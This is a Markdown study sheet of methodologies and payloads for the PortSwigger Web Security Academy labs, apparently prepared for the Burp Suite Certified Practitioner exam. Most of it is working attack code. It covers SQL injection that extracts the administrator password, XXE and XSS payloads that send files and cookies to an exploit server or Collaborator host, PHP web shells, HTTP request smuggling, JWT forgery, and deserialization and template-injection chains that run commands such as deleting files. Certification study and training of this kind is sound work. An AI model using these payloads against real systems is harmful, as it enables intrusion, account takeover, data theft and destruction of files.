# BSCP — Payloads & Μεθοδολογίες (PortSwigger Web Security Academy)

## SQL injection

### Blind SQL injection with conditional errors

**Methodology:** Blind SQLi on Oracle via the `TrackingId` cookie. Trigger a conditional error with `CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE ''` → HTTP 500 when the condition is true, 200 when false. Find the password length, then extract it char-by-char with `SUBSTR()` + Intruder (a-z, 0-9), reading the 500 status.

**Payload(s):**

Conditional error (true → 500, false → 200), confirms administrator exists:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Password length (increase >1, >2, ... until the error disappears → 20):
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Char-by-char with Intruder (offset = position, payload in §§):
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

---

### Blind SQL injection with out-of-band data exfiltration

**Methodology:** Oracle blind SQLi in the `TrackingId` cookie with no in-band feedback; use `EXTRACTVALUE` + XXE to force a DNS/HTTP lookup to Burp Collaborator, embedding the admin password in the subdomain to exfiltrate it OOB.

**Payload(s):**
```
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--
```

---

### SQL injection with filter bypass via XML encoding

**Methodology:** The `storeId` is sent inside XML and is injectable, but a WAF blocks the SQLi keywords. Since input is XML, encode the payload with XML character entities (e.g. Hackvertor `hex_entities`) — the WAF sees entities, the XML parser decodes them before the query runs. One column, so concatenate username/password.

**Payload(s):**

Confirm injection (evaluates to a different store):
```
<storeId>1+1</storeId>
```

Final exploit, WAF-bypassed with hex entities (Hackvertor):
```
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>
```

---

### SQL injection attack, listing the database contents on Oracle

**Methodology:** UNION-based SQLi on Oracle. Enumerate tables via `all_tables`, columns via `all_tab_columns`, then dump the credentials table. (Oracle needs `FROM dual` for dummy selects.)

**Payload(s):**

Column count / text columns:
```
'+UNION+SELECT+'abc','def'+FROM+dual--
```

List tables:
```
'+UNION+SELECT+table_name,NULL+FROM+all_tables--
```

List columns of the users table:
```
'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_ABCDEF'--
```

Dump credentials:
```
'+UNION+SELECT+USERNAME_ABCDEF,+PASSWORD_ABCDEF+FROM+USERS_ABCDEF--
```

---

### Blind SQL injection with conditional responses

**Methodology:** Boolean-based blind SQLi in the `TrackingId` cookie — a true condition returns "Welcome back", false doesn't. Confirm the oracle, find the password length, then extract it char-by-char with `SUBSTRING()` + Intruder.

**Payload(s):**

Boolean oracle (true shows "Welcome back", false doesn't):
```
TrackingId=xyz' AND '1'='1
```

Password length (increase >1, >2, ... until false → 20):
```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

Char-by-char with Intruder:
```
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='§a§
```

---

### Blind SQL injection with time delays and information retrieval

**Methodology:** Blind SQLi on PostgreSQL with no visible difference, so use `pg_sleep()` as a time-based oracle inside a `CASE WHEN` — a 10s delay means the condition is true. Find the password length, then extract it char-by-char with `SUBSTRING()` + Intruder.

**Payload(s):**

Time-based oracle (10s delay = true):
```
TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```

Password length (increase >1, >2, ... until no delay → 20):
```
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

Char-by-char with Intruder:
```
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

---

## Path traversal

### File path traversal, traversal sequences blocked with absolute path bypass

**Methodology:** Traversal sequences are stripped, but an absolute path works.

**Payload(s):**
```
filename=/etc/passwd
```

---

### File path traversal, traversal sequences stripped with superfluous URL-decode

**Methodology:** The server URL-decodes twice, so double-encode the traversal sequence (`%252f` → `%2f` → `/`).

**Payload(s):**
```
..%252f..%252f..%252fetc/passwd
```

---

### File path traversal, validation of start of path

**Methodology:** The app requires the path to start with the expected base directory, so prefix it and then traverse out.

**Payload(s):**
```
/var/www/images/../../../etc/passwd
```

---

### File path traversal, validation of file extension with null byte bypass

**Methodology:** The app requires the filename to end in an allowed extension; a null byte terminates the string so the real path is read while `.png` satisfies the check.

**Payload(s):**
```
../../../etc/passwd%00.png
```

---

## DOM-based XSS

### DOM XSS using web messages

**Methodology:** Page has an `addEventListener()` for web messages that sinks into the DOM; host an iframe on the exploit server that `postMessage()`s an XSS payload to it.

**Payload(s):**
```
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">
```

---

### DOM XSS using web messages and a JavaScript URL

**Methodology:** The web message listener does a weak `indexOf()` check for `"http:"`/`"https:"` anywhere in the message, then sends it to a `location.href` sink. Send a `javascript:` URL that satisfies the check by appending `//http:` as a comment.

**Payload(s):**
```
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

---

### DOM XSS using web messages and JSON.parse

**Methodology:** The web message is `JSON.parse()`d; the `load-channel` case sets an iframe `src` from the message's `url` property, with no origin check. Send a JSON web message whose `url` is a `javascript:` payload.

**Payload(s):**
```
<iframe src=https://YOUR-LAB-ID.web-security-academy.net/ onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'>
```

---

### DOM-based cookie manipulation

**Methodology:** The `lastViewedProduct` cookie stores the last product URL and is later reflected unsafely into the DOM. Load an iframe of a product URL with an XSS payload appended so it gets saved into the cookie, then redirect to the home page (via `onload`) where the poisoned cookie executes.

**Payload(s):**
```
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net';window.x=1;">
```

---

## XXE injection

### Blind XXE with out-of-band interaction via XML parameter entities

**Methodology:** Entity references are blocked, but parameter entities (`%`) work; define one pointing at Burp Collaborator to confirm blind OOB interaction.

**Payload(s):**
```
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> %xxe; ]>
```

---

### Exploiting blind XXE to retrieve data via error messages

**Methodology:** Host an external DTD that reads a file into a parameter entity, then references it in an invalid path so the file contents leak inside the parser's error message. Load the DTD from the vulnerable XML via a parameter entity.

**Payload(s):**

Malicious DTD hosted on exploit server:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

Injected into the stock-check XML to load the DTD:
```
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

---

### Exploiting blind XXE to exfiltrate data using a malicious external DTD

**Methodology:** Host an external DTD that reads a file into a parameter entity and sends it to Burp Collaborator as a query-string of an HTTP request. Load the DTD from the vulnerable XML; the file contents arrive in the Collaborator interaction.

**Payload(s):**

Malicious DTD hosted on exploit server:
```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://BURP-COLLABORATOR-SUBDOMAIN/?x=%file;'>">
%eval;
%exfil;
```

Injected into the stock-check XML to load the DTD:
```
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

---

## File upload vulnerabilities

### Remote code execution via polyglot web shell upload

**Methodology:** Server validates image content, so embed the PHP payload in the image's `Comment` EXIF field with ExifTool and save as `.php` (polyglot). Upload as avatar, then request the file and read the secret between the START/END markers in the response.

**Payload(s):**

Polyglot PHP/JPG via ExifTool:
```
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" <YOUR-INPUT-IMAGE>.jpg -o polyglot.php
```

Then fetch:
```
GET /files/avatars/polyglot.php
```

---

### Web shell upload via path traversal

**Methodology:** PHP uploads are allowed but the upload directory doesn't execute them. Use a directory traversal in the `filename` to drop the shell one level up (in `/files`, which does execute); the server strips `../` but URL-decodes, so encode the slash as `%2f`.

**Payload(s):**

PHP shell (`exploit.php`):
```
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Upload `filename` with URL-encoded traversal:
```
filename="..%2fexploit.php"
```

Then fetch:
```
GET /files/avatars/..%2fexploit.php
```

---

### Web shell upload via obfuscated file extension

**Methodology:** Only JPG/PNG are allowed, but a URL-encoded null byte truncates the filename — the validator sees `.jpg`, the filesystem saves `exploit.php`. Then request the PHP file to execute it.

**Payload(s):**

PHP shell (`exploit.php`):
```
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Upload `filename` with null byte before `.jpg`:
```
filename="exploit.php%00.jpg"
```

Then fetch:
```
GET /files/avatars/exploit.php
```

---

### Web shell upload via extension blacklist bypass

**Methodology:** `.php` is blacklisted, but the Apache server lets you upload a `.htaccess`. Upload a `.htaccess` that maps a custom extension (`.l33t`) to the PHP handler, then upload your shell as `exploit.l33t` and request it.

**Payload(s):**

First upload as `filename=".htaccess"` (Content-Type `text/plain`), body:
```
AddType application/x-httpd-php .l33t
```

Then upload the PHP shell as `filename="exploit.l33t"`:
```
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Then fetch:
```
GET /files/avatars/exploit.l33t
```

---

## Authentication vulnerabilities

### Password reset poisoning via middleware

**Methodology:** The reset link is built from the `X-Forwarded-Host` header, so add it pointing to the exploit server in the `POST /forgot-password` request with `username=carlos`. The victim's reset token lands in the exploit server access log; replay it in the real reset link to set a new password.

**Payload(s):**

In `POST /forgot-password` (with `username=carlos`):
```
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

Use stolen token in the legit reset link:
```
temp-forgot-password-token=STOLEN-TOKEN
```

---

### Offline password cracking

**Methodology:** The `stay-logged-in` cookie is `base64(username:md5(password))`. Steal it via stored XSS in a comment, decode it, then crack the MD5 hash offline (hashcat / search engine) to recover the password.

**Payload(s):**

Stored XSS to exfiltrate the cookie:
```
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```

Decoded cookie format (`username:md5HashOfPassword`):
```
carlos:26323c16d5f4dabff3bb136f2460a943
```

---

### 2FA broken logic

**Methodology:** The `verify` parameter in `POST /login2` controls which user's 2FA is checked and isn't tied to the session. Send `GET /login2` with `verify=carlos` to generate his 2FA code, log in with your own creds, then brute-force the `mfa-code` in Intruder with `verify=carlos`.

**Payload(s):**

Set in the login2 requests to target the victim:
```
verify=carlos
```

Intruder payload position (brute-force 4-digit code):
```
mfa-code=§0000§
```

---

## Request smuggling

### Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

**Methodology:** The front-end uses `Content-Length` and the back-end uses `Transfer-Encoding: chunked` (CL.TE). The chunked body is terminated early with `0`, so the back-end treats the rest as the start of a new request — smuggling a request to `/admin`, which the front-end never sees and so never blocks. The back-end requires `Host: localhost`, so the smuggled request is padded with its own `Content-Length` to swallow the next request's headers and avoid a conflicting Host.

**Payload(s):**

Send twice (second request completes the smuggled one), deletes carlos:
```
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

---

### Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability

**Methodology:** The front-end uses `Transfer-Encoding: chunked` and the back-end uses `Content-Length` (TE.CL). The front-end forwards the whole chunked body, but the back-end stops reading at `Content-Length: 4`, so the rest is treated as a smuggled request to `/admin`. Uncheck "Update Content-Length" in Repeater; the chunk size (hex) must cover the smuggled request, and you need a trailing `\r\n\r\n` after the final `0`.

**Payload(s):**

Send twice, deletes carlos:
```
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0
```

---

## JWT attacks

### JWT authentication bypass via kid header path traversal

**Methodology:** The `kid` header points to the file used as the signing key. Generate a symmetric key with an empty `k` (base64 of a null byte), set `kid` to a path-traversal pointing at a predictable file like `/dev/null`, set `sub` to `administrator`, and sign with that key — the server reads `/dev/null` (empty) as the secret and the signature validates.

**Payload(s):**

`kid` header value (path traversal to predictable file):
```
../../../../../../../dev/null
```

Payload claim:
```
sub = administrator
```

---

### JWT authentication bypass via jwk header injection

**Methodology:** The server trusts a public key embedded in the token's `jwk` header instead of only its own key. Generate an RSA key in JWT Editor, set `sub` to administrator, then use Attack > Embedded JWK to sign the token with your key and inject the matching public key in the `jwk` header.

**Payload(s):**

Payload claim:
```
sub = administrator
```

Non-code steps: JWT Editor > New RSA Key > Generate; in the JSON Web Token tab click Attack > Embedded JWK, select your key. (Manual alt: add `jwk` to the header and match the token's `kid` to the key's `kid`.)

---

### JWT authentication bypass via weak signing key

**Methodology:** The token is signed with a weak secret from a known wordlist. Brute-force it with hashcat, Base64-encode it as the `k` of a new symmetric key in JWT Editor, set `sub` to administrator and re-sign.

**Payload(s):**

Brute-force the secret (reveals `secret1`):
```
hashcat -a 0 -m 16500 <YOUR-JWT> /path/to/jwt.secrets.list
```

Then in JWT Editor: new Symmetric Key, set `k` = Base64(secret), set payload claim and re-sign:
```
sub = administrator
```

---

## CSRF

### CSRF where Referer validation depends on header being present

**Methodology:** The server validates the `Referer` only when it's present — if the header is missing, the request is accepted. Host a normal CSRF PoC and suppress the Referer with a `no-referrer` meta tag.

**Payload(s):**

Add to the CSRF PoC page to drop the Referer header:
```
<meta name="referrer" content="no-referrer">
```

---

### CSRF with broken Referer validation

**Methodology:** The server accepts any Referer that *contains* the expected domain anywhere. In the CSRF PoC, use `history.pushState()` to put the target domain in the exploit page's query string so it leaks into the Referer, and add a `Referrer-Policy: unsafe-url` header so the browser sends the full URL.

**Payload(s):**

In the PoC JavaScript (put target domain in the query string):
```
history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net")
```

Add to the exploit server "Head" section so the full URL is sent:
```
Referrer-Policy: unsafe-url
```

---

### CSRF where token is duplicated in cookie

**Methodology:** The server only checks that the `csrf` body param matches the `csrf` cookie, not that it's a real token. The search function reflects input into `Set-Cookie` (CRLF injection), so inject a known `csrf` cookie into the victim, then submit the form with the same value.

**Payload(s):**

CRLF cookie injection via search:
```
/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

In the PoC: set the form's `csrf=fake` and inject the cookie before submitting:
```
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();"/>
```

---

### CSRF where token validation depends on token being present

**Methodology:** The server validates the `csrf` token only when it's present — omit the parameter entirely and the request is accepted. Build a CSRF PoC with no `csrf` field.

**Payload(s):**

PoC form (no csrf parameter):
```
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="pwned@evil.net">
</form>
<script>
  document.forms[0].submit();
</script>
```

---

## OAuth authentication

### OAuth account hijacking via redirect_uri

**Methodology:** The OAuth server doesn't validate `redirect_uri`, so point it at your exploit server to leak the victim's authorization `code`. Host an iframe that silently triggers the auth flow; then use the stolen code on the real callback to log in as the victim.

**Payload(s):**

Iframe at `/exploit` to leak the victim's code:
```
<iframe src="https://oauth-YOUR-LAB-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```

Use stolen code on the real callback:
```
https://YOUR-LAB-ID.web-security-academy.net/oauth-callback?code=STOLEN-CODE
```

---

## SSRF

### SSRF with filter bypass via open redirection vulnerability

**Methodology:** The `stockApi` parameter can't reach internal hosts directly (filtered), but the `path` parameter in `/product/nextProduct` is an open redirect. Point `stockApi` at that open redirect to bounce the server-side request to the internal admin interface.

**Payload(s):**

Reach admin via open redirect:
```
/product/nextProduct?path=http://192.168.0.12:8080/admin
```

Delete carlos:
```
/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

---

### Blind SSRF with out-of-band detection

**Methodology:** The `Referer` header is fetched server-side. Replace it with a Burp Collaborator domain and poll to confirm the blind SSRF via DNS/HTTP interactions.

**Payload(s):**
```
Referer: http://BURP-COLLABORATOR-SUBDOMAIN
```

---

### SSRF with blacklist-based input filter

**Methodology:** `stockApi` blocks `127.0.0.1` and `localhost`. Bypass with an alternative loopback representation (`127.1`), and bypass the `/admin` block by double-URL-encoding a character (`a` → `%2561`).

**Payload(s):**

Loopback bypass:
```
http://127.1/
```

Reach admin with double-URL-encoded `a`:
```
http://127.1/%2561dmin
```

---

## Web cache poisoning

### Web cache poisoning via an unkeyed query parameter

**Methodology:** The `utm_content` query parameter is reflected but unkeyed (not part of the cache key), found via Param Miner. Inject an XSS payload through it and replay until the response is cached, poisoning the home page for all users.

**Payload(s):**
```
GET /?utm_content='/><script>alert(1)</script>
```

---

### Web cache poisoning with an unkeyed header

**Methodology:** The `X-Forwarded-Host` header is unkeyed but is used to build the absolute URL for importing `/resources/js/tracking.js`. Host a malicious `tracking.js` on the exploit server, then poison the cache by sending the header pointing at it so victims load your script.

**Payload(s):**

Malicious JS hosted at `/resources/js/tracking.js` on exploit server:
```
alert(document.cookie)
```

Unkeyed header to poison the cache:
```
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

---

### Web cache poisoning via a fat GET request

**Methodology:** `/js/geolocate.js?callback=...` is JSONP. A duplicate `callback` sent in the request body overrides the function name in the response, but the cache key only uses the query-string `callback`. Send a "fat GET" (GET with a body) so the cached response contains your JS while the key stays the clean URL.

**Payload(s):**

Fat GET — query-string callback keeps the cache key, body callback poisons the response:
```
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

callback=alert(1)
```

---

### Web cache poisoning with multiple headers

**Methodology:** `X-Forwarded-Scheme: nothttps` triggers a 302 redirect to HTTPS, and when combined, `X-Forwarded-Host` controls the redirect's host. Together they build the `/resources/js/tracking.js` import URL pointing at your exploit server. Cache the response so victims load your JS.

**Payload(s):**

Both headers together (poison `tracking.js` import):
```
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

Malicious JS hosted at `/resources/js/tracking.js` on exploit server:
```
alert(document.cookie)
```

---

## Insecure deserialization

### Arbitrary object injection in PHP

**Methodology:** The session cookie is a serialized PHP object. Leak the source of `/libs/CustomTemplate.php` by appending `~` to the filename, revealing a `__destruct()` that calls `unlink()` on `lock_file_path`. Craft a serialized `CustomTemplate` object with `lock_file_path` set to the target file; on deserialization `__destruct()` deletes it.

**Payload(s):**

Read source (append `~`):
```
GET /libs/CustomTemplate.php~
```

Serialized PHP object (then Base64 + URL-encode into the session cookie):
```
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

---

### Exploiting Java deserialization with Apache Commons

**Methodology:** The session cookie is a serialized Java object and the app has Apache Commons Collections on the classpath. Use ysoserial to build a CommonsCollections4 gadget-chain payload that runs a command, then Base64 + URL-encode it into the cookie.

**Payload(s):**

Generate the payload (Java 15 and below):
```
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64
```

Then replace the session cookie with the output and URL-encode the whole cookie.

---

### Exploiting Ruby deserialization using a documented gadget chain

**Methodology:** The session cookie is a marshaled Ruby object. Use the documented "Universal Deserialisation Gadget for Ruby 2.x-3.x" by vakzz (devcraft.io) to build an RCE payload, then Base64 + URL-encode it into the cookie.

**Payload(s):**

No payload shown on the lab page — grab the gadget-chain script from devcraft.io and modify it:
- Change the executed command from `id` to `rm /home/carlos/morale.txt`
- Replace the final two lines with:
```
puts Base64.encode64(payload)
```
Run it, put the Base64 output in the session cookie, then URL-encode the cookie.

---

### Exploiting PHP deserialization with a pre-built gadget chain

**Methodology:** The session cookie is a serialized PHP object signed with an HMAC-SHA1. A developer comment leaks `/cgi-bin/phpinfo.php`, which exposes the `SECRET_KEY`. Build a Symfony RCE gadget chain with PHPGGC, then sign it with the leaked key to forge a valid cookie.

**Payload(s):**

Generate the gadget chain (Symfony):
```
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64
```

PHP script to sign it into a valid cookie:
```
<?php
$object = "OBJECT-GENERATED-BY-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY-FROM-PHPINFO.PHP";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
```

---

## Information disclosure

### Information disclosure in version control history

**Step 1 — Find the exposed .git**
Browse to `/.git` and confirm the whole Git directory is served.
```
https://YOUR-LAB-ID.web-security-academy.net/.git/
```

**Step 2 — Download / reconstruct the repo locally**
git-dumper rebuilds the entire `.git` directory locally (objects, refs, etc.).
```
git-dumper https://YOUR-LAB-ID.web-security-academy.net/.git/ ./dumped-repo
```
Alternatively (official solution), a simple mirror with wget:
```
wget -r https://YOUR-LAB-ID.web-security-academy.net/.git/
```

**Step 3 — Go in and inspect the history**
List all commits (including ones no longer in the current HEAD).
```
cd dumped-repo
git log --all --oneline
```

**Step 4 — Search the whole history for sensitive data**
`-p` shows the full diff of every commit, so you see anything ever added/removed. Here a commit "Remove admin password from config" still exposes the hard-coded password in the `admin.conf` diff.
```
git log -p --all | grep -i "password\|secret\|api_key\|token"
```
Then log in as administrator with the leaked password and delete carlos.

---

## HTTP Host header attacks

### Routing-based SSRF

**Methodology:** The front-end routes requests based on the `Host` header, so a spoofed Host makes the middleware proxy to an arbitrary host. Brute-force the internal IP range in the Host header to find the admin host (302 to /admin), then craft the delete request manually (CSRF token + session cookie from the response).

**Payload(s):**

Intruder on Host header, numbers 0-255 on last octet:
```
Host: 192.168.0.§0§
```

Final delete request (grab fresh CSRF token + session cookie from the admin response, then change method to POST):
```
GET /admin/delete?csrf=QCT5OmPeAAPnyTKyETt29LszLL7CbPop&username=carlos
```

---

### SSRF via flawed request parsing

**Methodology:** The Host header is validated, but supplying an absolute URL in the request line bypasses it — the app then validates the URL and routes based on the Host. Use the Host header to scan `192.168.0.0/24` for the admin host, then target `/admin/delete` via the absolute URL.

**Payload(s):**

Absolute URL in request line + arbitrary Host (confirm SSRF with Collaborator):
```
GET https://YOUR-LAB-ID.web-security-academy.net/
Host: BURP-COLLABORATOR-SUBDOMAIN
```

Final delete (absolute URL to /admin/delete, grab CSRF + cookie, change method to POST):
```
GET https://YOUR-LAB-ID.web-security-academy.net/admin/delete?csrf=QCT5OmPeAAPnyTKyETt29LszLL7CbPop&username=carlos
```

---

## Business logic vulnerabilities

### Authentication bypass via flawed state machine

**Methodology:** After `POST /login` the app expects a `GET /role-selector` step to set your role; skipping it leaves the role at its default (`administrator`). With intercept on, forward the login request but drop the `GET /role-selector` request, then browse to the home page — you now have admin access.

**Payload(s):**

No payload — logic flaw. Key move: drop this request after logging in:
```
GET /role-selector
```

---

### Inconsistent handling of exceptional input

**Methodology:** The server truncates emails to 255 chars *after* validating the domain. Register with a long email where `@dontwannacry.com` ends exactly at char 255, with your real mail server as a trailing subdomain so you still receive the confirmation.

**Payload(s):**

Pad `very-long-string` so the `m` of `@dontwannacry.com` is char 255:
```
very-long-string@dontwannacry.com.YOUR-EMAIL-ID.web-security-academy.net
```

---

### Weak isolation on dual-use endpoint

**Methodology:** The change-password endpoint skips the current-password check when the `current-password` parameter is absent, and it changes whichever user the `username` parameter names. Drop `current-password` and set `username=administrator` to take over the admin account.

**Payload(s):**

In `POST /my-account/change-password` (remove `current-password`, set target):
```
username=administrator&new-password-1=PWN&new-password-2=PWN
```

---

## Cross-site scripting (XSS)

### Reflected XSS protected by very strict CSP, with dangling markup attack

**Methodology:** CSP blocks script execution, but the CSP has no `form-action` directive. Inject a `<button formaction>` that redirects the email-change form to your exploit server. Use `formmethod=get` to leak the CSRF token into the URL, then host a script that reads the token and auto-submits a POST to change the victim's email. (Bypass client-side validation by keeping a valid email prefix + `">`.)

**Payload(s):**

Inject button to capture CSRF via GET (token lands in exploit-server URL):
```
https://YOUR-LAB-ID.web-security-academy.net/my-account?email=foo@bar"><button formaction="https://exploit-YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit" formmethod="get">Click me</button>
```

Final exploit-server body (reads csrf from URL, auto-submits email change; else redirects to plant the button):
```
<body>
<script>
const academyFrontend = "https://your-lab-url.net/";
const exploitServer = "https://your-exploit-server.net/exploit";

const url = new URL(location);
const csrf = url.searchParams.get('csrf');

if (csrf) {
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');

    token.name = 'csrf';
    token.value = csrf;

    email.name = 'email';
    email.value = 'hacker@evil-user.net';

    form.method = 'post';
    form.action = `${academyFrontend}my-account/change-email`;
    form.append(email);
    form.append(token);
    document.documentElement.append(form);
    form.submit();

} else {
    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
```

---

### DOM XSS in document.write sink using location.search inside a select element

**Methodology:** The `storeId` param (from `location.search`) is written via `document.write` into an `<option>` inside a `<select>`. Break out of the select element, then inject an `<img onerror>` payload.

**Payload(s):**
```
product?productId=1&storeId="></select><img%20src=1%20onerror=alert(1)>
```

---

### Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

**Methodology:** Input is reflected in a JS string; single quotes are backslash-escaped but backslashes aren't. Send `\'` so the escaping backslash is itself escaped, leaving your quote free to break out of the string.

**Payload(s):**
```
\'-alert(1)//
```

---

### Reflected DOM XSS

**Methodology:** The search string is reflected in a JSON response that `searchResults.js` passes to `eval()`. Quotes are escaped but backslashes aren't, so a `\"` cancels the escaping and breaks out of the JSON string; close with `}//` to truncate the object.

**Payload(s):**
```
\"-alert(1)}//
```

---

### Reflected XSS into a JavaScript string with single quote and backslash escaped

**Methodology:** Both single quote and backslash are escaped, so you can't break out of the JS string. Instead, break out of the `<script>` block entirely with `</script>` and inject a new script.

**Payload(s):**
```
</script><script>alert(1)</script>
```

---

## Server-side template injection

### Basic server-side template injection (code context)

**Methodology:** The `blog-post-author-display` parameter is injected into a Tornado template in code context (`user.name`). Break out of the expression with `}}`, then inject Tornado/Python syntax to import `os` and run a system command (URL-encode when sending).

**Payload(s):**

Probe (code-context SSTI → name shows `49}}`):
```
blog-post-author-display=user.name}}{{7*7}}
```

RCE (URL-encoded):
```
blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')
```

---

### Server-side template injection in an unknown language with a documented exploit

**Methodology:** Fuzz the `message` param with mixed template syntax to trigger an error that reveals the engine (Handlebars). Then use the documented Handlebars SSTI gadget chain (by @Zombiehelp54) to reach `require("child_process").exec()` for RCE. URL-encode it into the `message` parameter.

**Payload(s):**

Fuzz string to identify the engine:
```
${{<%[%'"}}%\
```

Handlebars RCE gadget chain (goes in `message`, URL-encoded):
```
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

---

### Basic server-side template injection

**Methodology:** The `message` parameter is rendered through an ERB (Ruby) template. Confirm with a math probe, then use `system()` for RCE.

**Payload(s):**

Probe (renders 49):
```
<%= 7*7 %>
```

RCE:
```
<%= system("rm /home/carlos/morale.txt") %>
```

---
